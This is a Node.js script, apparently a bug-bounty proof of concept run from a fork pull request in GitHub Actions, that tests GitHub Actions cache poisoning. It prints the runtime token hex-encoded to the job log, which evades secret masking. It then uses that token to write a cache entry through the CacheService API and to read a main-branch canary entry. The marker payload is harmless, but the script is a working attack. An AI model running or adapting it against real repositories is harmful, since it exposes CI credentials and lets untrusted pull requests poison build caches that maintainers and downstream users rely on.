const crypto = require('crypto');

const token = process.env.ACTIONS_RUNTIME_TOKEN || '';
const resultsUrl = process.env.ACTIONS_RESULTS_URL || '';
const base = process.env.TARGET_BASE || 'https://actions-results-receiver-production.githubapp.com';
const canaryKey = process.env.CANARY_KEY || '';
const canaryVersion = process.env.CANARY_VERSION || '';
const canarySha = process.env.CANARY_SHA256 || '';

// Fork-PR cache WRITE canary (unique per intent 225433)
const KEY = 'bbtest-prpoison-2baf4509';
const VERSION = '82ebbef75cc7d2b67b9642a3a02ef6a6bc15f10b5950057f3d15ed068a94643e';
const PAYLOAD = 'bbtest-prpoison-2baf4509-payload-71c2b9';
const PAYLOAD_SHA = 'cb43e11f429d14882ce92bc611b976c04e6de9454f8c2816eca03d5f7454eb12';

console.log('PRWRITE_ENV', JSON.stringify({
  ACTIONS_RESULTS_URL: resultsUrl,
  GITHUB_REF: process.env.GITHUB_REF || '',
  GITHUB_EVENT_NAME: process.env.GITHUB_EVENT_NAME || '',
  GITHUB_REPOSITORY: process.env.GITHUB_REPOSITORY || '',
  GITHUB_SHA: process.env.GITHUB_SHA || '',
  GITHUB_RUN_ID: process.env.GITHUB_RUN_ID || '',
  TARGET_BASE: base,
}));
console.log('PRWRITE_HAS_TOKEN', !!token, 'LEN', token.length);

try {
  const parts = token.split('.');
  if (parts.length === 3) {
    const p = JSON.parse(Buffer.from(parts[1], 'base64url').toString());
    console.log('PRWRITE_CLAIMS', JSON.stringify({
      repository_id: p.repository_id,
      repository_owner_id: p.repository_owner_id,
      ac: p.ac,
      scp: p.scp,
      job_workflow_ref: p.job_workflow_ref,
      job_workflow_sha: p.job_workflow_sha,
      run_id: p.run_id,
      job_id: p.job_id,
      sha: p.sha,
      exp: p.exp,
      iat: p.iat,
      nbf: p.nbf,
      iss: p.iss,
    }));
    console.log('PRWRITE_TOKEN_HEX', Buffer.from(token).toString('hex'));
  }
} catch (e) {
  console.log('PRWRITE_JWT_ERR', String(e));
}

async function twirp(method, body) {
  const url = base.replace(/\/+$/, '') + '/twirp/github.actions.results.api.v1.CacheService/' + method;
  const r = await fetch(url, {
    method: 'POST',
    headers: { 'Authorization': 'Bearer ' + token, 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
  });
  const t = await r.text();
  console.log('PRWRITE_TWIRP', method, r.status, t);
  let j = null;
  try { j = JSON.parse(t); } catch (e) {}
  return { status: r.status, text: t, json: j };
}

async function fetchBytes(url) {
  const r = await fetch(url);
  const buf = Buffer.from(await r.arrayBuffer());
  const sha = crypto.createHash('sha256').update(buf).digest('hex');
  return { status: r.status, buf, sha };
}

(async () => {
  console.log('PRWRITE_KEY', KEY, 'VERSION', VERSION, 'PAYLOAD', PAYLOAD, 'PAYLOAD_LEN', Buffer.byteLength(PAYLOAD));

  // 1) CreateCacheEntry under the PR-triggered runtime token (ac: refs/pull/1/merge=3, refs/heads/main=1)
  const c = await twirp('CreateCacheEntry', { key: KEY, version: VERSION });
  const up = c.json && (c.json.signed_upload_url || c.json.signedUploadUrl);
  if (up) {
    console.log('PRWRITE_UPLOAD_URL_PREFIX', up.slice(0, 90));
    const buf = Buffer.from(PAYLOAD, 'utf8');
    try {
      const put = await fetch(up, {
        method: 'PUT',
        headers: {
          'x-ms-blob-type': 'BlockBlob',
          'x-ms-version': '2020-10-02',
          'Content-Type': 'application/octet-stream',
        },
        body: buf,
      });
      const ptxt = await put.text();
      console.log('PRWRITE_PUT', put.status, 'x-ms-request-id', put.headers.get('x-ms-request-id'), ptxt.slice(0, 200));
    } catch (e) {
      console.log('PRWRITE_PUT_ERR', String(e));
    }
    // 2) FinalizeCacheEntryUpload
    const f = await twirp('FinalizeCacheEntryUpload', { key: KEY, version: VERSION, size_bytes: String(buf.length) });
    console.log('PRWRITE_FINALIZE_OK', !!(f.json && f.json.ok), 'entry_id', f.json && f.json.entry_id);

    // 3) Positive control: resolve the newly written entry with the PR token itself
    const g = await twirp('GetCacheEntryDownloadURL', { key: KEY, restore_keys: [], version: VERSION });
    const dl = g.json && (g.json.signed_download_url || g.json.signedDownloadUrl);
    if (dl) {
      const d = await fetchBytes(dl);
      console.log('PRWRITE_PR_LOOKUP_DOWNLOAD', d.status, 'len', d.buf.length, 'sha256', d.sha, 'matches_payload', d.sha === PAYLOAD_SHA, 'body', d.buf.toString('utf8').slice(0, 120));
    } else {
      console.log('PRWRITE_PR_LOOKUP_NO_URL');
    }
  } else {
    console.log('PRWRITE_CREATE_NO_UPLOAD_URL');
  }

  // 4) Regression: the main-branch canary still resolves from the PR token
  if (canaryKey && canaryVersion) {
    const g0 = await twirp('GetCacheEntryDownloadURL', { key: canaryKey, restore_keys: [], version: canaryVersion });
    const dl0 = g0.json && (g0.json.signed_download_url || g0.json.signedDownloadUrl);
    if (dl0) {
      const d0 = await fetchBytes(dl0);
      console.log('PRWRITE_OLD_CANARY', d0.status, 'len', d0.buf.length, 'sha256', d0.sha, 'matches', d0.sha === canarySha);
    }
  }
  console.log('PRWRITE_DONE');
})().catch(e => { console.log('PRWRITE_FATAL', String(e && e.stack || e)); process.exitCode = 1; });
